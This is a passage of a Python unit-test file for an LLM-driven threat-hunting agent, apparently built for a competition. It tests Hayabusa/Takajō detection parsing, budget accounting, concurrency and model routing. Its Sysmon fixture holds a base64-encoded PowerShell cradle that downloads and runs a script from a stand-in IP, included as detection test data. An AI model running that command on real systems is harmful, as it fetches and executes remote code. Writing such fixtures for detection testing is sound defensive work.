            "<Computer>WKS-01.corp.local</Computer>"
            "</System>"
            "<EventData>"
            '<Data Name="Image">C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe</Data>'
            '<Data Name="CommandLine">powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADkALwBhAC4AcABzADEAJwApAA==</Data>'
            '<Data Name="ParentImage">C:\\Windows\\System32\\cmd.exe</Data>'
            '<Data Name="User">CORP\\alice</Data>'
            "</EventData>"
            "</Event>"
        )
        flat = xml_event_to_hayabusa_json(xml_sample, record_id=42)
        self.assertIsNotNone(flat)
        self.assertEqual(flat["EventRecordID"], 42)
        self.assertEqual(flat["EventID"], 1)
        self.assertEqual(flat["Computer"], "WKS-01.corp.local")
        self.assertIn("powershell.exe", flat["CommandLine"])
        self.assertEqual(
            extract_hayabusa_ta_ids(["Exec", "DefEvas", "LatMov"], ["T1059.001"]),
            ["TA0002", "TA0005", "TA0008"],
        )

        # 2. Hayabusa JSONL + Takajō CSV parsing & graceful missing-binary fallback
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            hb_jsonl = root / "hb.jsonl"
            hb_jsonl.write_text(
                "\n".join(
                    [
                        json.dumps(
                            {
                                "Timestamp": "2026-01-15 10:00:00.000 +00:00",
                                "RuleTitle": "PowerShell Base64 Encoded IEX Cmdlet",
                                "Level": "high",
                                "Channel": "Sysmon",
                                "EventID": 1,
                                "MitreTactics": ["Exec"],
                                "MitreTags": ["T1059.001"],
                                "Details": {"Computer": "WKS-01.corp.local", "RecordID": 42},
                            }
                        ),
                        json.dumps(
                            {
                                "Timestamp": "2026-01-15 10:01:00.000 +00:00",
                                "RuleTitle": "Benign Info Event",
                                "Level": "info",
                                "Channel": "Sysmon",
                                "EventID": 1,
                                "Details": {"Computer": "WKS-01.corp.local", "RecordID": 43},
                            }
                        ),
                    ]
                )
                + "\n",
                encoding="utf-8",
            )
            dets, lookup = parse_hayabusa_jsonl(hb_jsonl, {42: "pr-hb-1", 43: "pr-hb-2"})
            self.assertEqual(len(dets), 1)
            self.assertEqual(dets[0]["level"], "high")
            self.assertEqual(dets[0]["ta_ids"], ["TA0002"])
            self.assertEqual(dets[0]["matches"][0]["physical_record_id"], "pr-hb-1")

            tk_csv = root / "tk.csv"
            tk_csv.write_text(
                "Timestamp,Computer,Level,RuleTitle,Process,CommandLine\n"
                "2026-01-15 10:00:00.000 +00:00,WKS-01.corp.local,high,Proc Exec,powershell.exe,-enc ...\n",
                encoding="utf-8",
            )
            tk_hits = parse_takajo_suspicious_csv(tk_csv, lookup)
            self.assertEqual(len(tk_hits), 1)
            self.assertEqual(tk_hits[0]["physical_record_id"], "pr-hb-1")

            # Live binary check when bundled locally
            scen_dir = root / "xml_scen"
            data_dir = scen_dir / "data" / "WKS-01"
            data_dir.mkdir(parents=True)
            (data_dir / "sysmon.xml").write_text(xml_sample + "\n", encoding="utf-8")
            (scen_dir / "Label_Index.json").write_text(
                json.dumps({"pr-hb-1": {"filepath": "data/WKS-01/sysmon.xml", "linenumber": 1}}),
                encoding="utf-8",
            )
            ls = ScenarioLogStore("xml_scen", scen_dir / "Label_Index.json", scen_dir / "data")

            # Missing binary fallback
            with patch.dict(os.environ, {"HAYABUSA_HOME": str(root / "missing_hb")}):
                self.assertIsNone(find_hayabusa_home())
                missing_res = HayabusaTakajoRunner(ls, root / "hb_missing").scan()
                self.assertFalse(missing_res.available)
                self.assertEqual(missing_res.detections, [])

            if find_hayabusa_home() is not None:
                live_res = HayabusaTakajoRunner(ls, root / "hb_live").scan(timeout_seconds=30)
                self.assertTrue(live_res.available)
                self.assertEqual(live_res.xml_events_exported, 1)
                self.assertGreaterEqual(len(live_res.detections), 1)
                self.assertEqual(live_res.detections[0]["matches"][0]["physical_record_id"], "pr-hb-1")
                self.assertIsNotNone(find_takajo_bin())

            # 3. Stage-0 union in LangGraphThreatHunter & has_unexplained_stage0_leads
            ledger = BudgetLedger(root / "b.db", run_id="r22", hard_limit_rmb=10.0, mode="global", total_scenarios=1)
            hunter = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(base_url="http://localhost:9999/v1", api_key="test"),
                workdir=root / "hunter_union",
                run_id="r22",
                budget_ledger=ledger,
            )
            mock_hb = HayabusaTakajoResult(
                detections=dets,
                takajo_hits=tk_hits,
                available=True,
                xml_events_exported=1,
            )
            with patch("submission_agent.langgraph_agent.HayabusaTakajoRunner.scan", return_value=mock_hb):
                hunter.node_stage0({})
            self.assertTrue(hunter.stage0_profile.get("hayabusa_takajo_seeds"))
            has_unexp, unexp_list = has_unexplained_stage0_leads(hunter.stage0_profile, [])
            self.assertTrue(has_unexp)
            self.assertTrue(any(x.startswith(("hayabusa:", "takajo:")) for x in unexp_list))
            hunter.evidence_store.close()
            ledger.close()

        # 4. Upgraded skills.py (6 skills, aliases, surface routing, recommendation)
        self.assertEqual(len(SKILLS_REGISTRY), 6)
        alias_delta = load_skill_delta("windows_hayabusa_host_hunting", "triage", available_surfaces={"windows": True})
        self.assertEqual(alias_delta["active_skill"], "host_hunting")
        self.assertTrue(alias_delta["pivot_axes"])
        web_redirect = load_skill_delta("web_initial_access_hunting", "check web", available_surfaces={"windows": True, "web": False})
        self.assertEqual(web_redirect["active_skill"], "host_hunting")
        self.assertEqual(web_redirect["redirected_from"], "web_initial_access_hunting")
        rec = recommend_skills_for_scenario({"windows": True, "zeek": True, "multi_host": True}, {"hayabusa_takajo_seeds": [{"rule": "x"}]})
        self.assertEqual(rec["primary"], "host_hunting")
        self.assertIn("network_and_lateral_hunting", rec["secondary"])

    def test_23_seven_way_concurrency_budget_fixes_and_flagship_turn_cap(self) -> None:
        from concurrent.futures import ThreadPoolExecutor
        from types import SimpleNamespace
        from unittest.mock import patch
        from submission_agent import runner

        self.assertEqual(runner.MAX_SCENARIO_WORKERS, 7)

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            # 1. mark_scenario_finished frees 0-LLM-call scenario's reserved floor
            ledger = BudgetLedger(
                root / "b_fin.db",
                run_id="r23a",
                hard_limit_rmb=10.0,
                mode="global",
                total_scenarios=2,
                safety_margin=0.0,
                floor_ratio=0.65,
                elastic_cap_per_scenario_rmb=5.0,
            )
            rem_before = ledger.scenario_remaining_rmb("s1")
            ledger.mark_scenario_finished("s2")
            rem_after = ledger.scenario_remaining_rmb("s1")
            self.assertGreater(rem_after, rem_before)
            self.assertAlmostEqual(rem_after, 8.25, places=4)
            ledger.close()

            # 2. 429 rate-limit error releases reservation without charge (0 RMB, 0 settlements)
            ledger_429 = BudgetLedger(root / "b_429.db", run_id="r23b", hard_limit_rmb=10.0, mode="global", total_scenarios=1)
            client_429 = CompetitionLLMClient(
                base_url="http://localhost:9999/v1",
                api_key="test",
                available_models=["deepseek-v4.1-flash"],
                budget_ledger=ledger_429,
                max_retries=0,
            )
            fake_openai = SimpleNamespace(
                chat=SimpleNamespace(
                    completions=SimpleNamespace(
                        create=lambda **kw: (_ for _ in ()).throw(RuntimeError("Error code: 429 - rate limit exceeded"))
                    )
                )
            )
            with patch.object(client_429, "_get_client", return_value=fake_openai):
                with self.assertRaises(RuntimeError):
                    client_429.chat_completion(messages=[{"role": "user", "content": "hi"}], scenario_id="s429")
            summ = ledger_429.summary()
            self.assertEqual(summ["calls"], 0)
            self.assertEqual(summ["total_cost_rmb"], 0.0)
            ledger_429.close()

            # 3. 7 concurrent worker threads reserving & settling safely on shared BudgetLedger + CompetitionLLMClient
            ledger_7 = BudgetLedger(root / "b_7.db", run_id="r23c", hard_limit_rmb=18.8, mode="global", total_scenarios=21)
            client_7 = CompetitionLLMClient(
                base_url="http://localhost:9999/v1",
                api_key="test",
                available_models=["glm-5.3", "deepseek-v4.1-flash"],
                budget_ledger=ledger_7,
                max_retries=0,
            )
            fake_ok_openai = SimpleNamespace(
                chat=SimpleNamespace(
                    completions=SimpleNamespace(
                        create=lambda **kw: SimpleNamespace(
                            choices=[SimpleNamespace(finish_reason="stop", message=SimpleNamespace(content="ok", tool_calls=[]))],
                            usage=SimpleNamespace(
                                prompt_tokens=1000,
                                completion_tokens=100,
                                prompt_tokens_details=SimpleNamespace(cached_tokens=800),
                                completion_tokens_details=SimpleNamespace(reasoning_tokens=0),
                            ),
                        )
                    )
                )
            )
            with patch.object(client_7, "_get_client", return_value=fake_ok_openai):
                with ThreadPoolExecutor(max_workers=7) as pool:
                    futs = [
                        pool.submit(
                            client_7.chat_completion,
                            messages=[{"role": "user", "content": f"scen-{i}"}],
                            role="triage_scout",
                            scenario_id=f"scen-{i}",
                        )
                        for i in range(7)
                    ]
                    for fut in futs:
                        fut.result()
            self.assertEqual(ledger_7.summary()["calls"], 7)
            ledger_7.close()

            # 4. Flagship turn cap on zero-Tier1 scenario: turns 0..2 -> chain_investigator_flagship, turn 3 -> chain_investigator
            _, idx_p, data_d = _create_synthetic_scenario(root)
            ls = ScenarioLogStore("v23_scen", idx_p, data_d)
            ledger_f = BudgetLedger(root / "b_f.db", run_id="r23d", hard_limit_rmb=18.8, mode="global", total_scenarios=21)
            hunter = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(base_url="http://localhost:9999/v1", api_key="test", available_models=["glm-5.3", "deepseek-v4.1-flash"]),
                workdir=root / "h23",
                run_id="r23d",
                budget_ledger=ledger_f,
            )
            roles_seen: list[str] = []

            def fake_cap_chat(**kwargs):
                roles_seen.append(kwargs["role"])
                return SimpleNamespace(
                    choices=[SimpleNamespace(finish_reason="stop", message=SimpleNamespace(content="done", tool_calls=[]))],
                    usage=None,
                )

            with patch.object(hunter.llm_client, "chat_completion", side_effect=fake_cap_chat):
                for t in range(4):
                    hunter.node_core_hunter({"messages": [], "turn_idx": t})
            self.assertEqual(
                roles_seen,
                ["chain_investigator_flagship", "chain_investigator_flagship", "chain_investigator_flagship", "chain_investigator"],
            )
            hunter.evidence_store.close()
            ledger_f.close()


if __name__ == "__main__":
    unittest.main(verbosity=2)
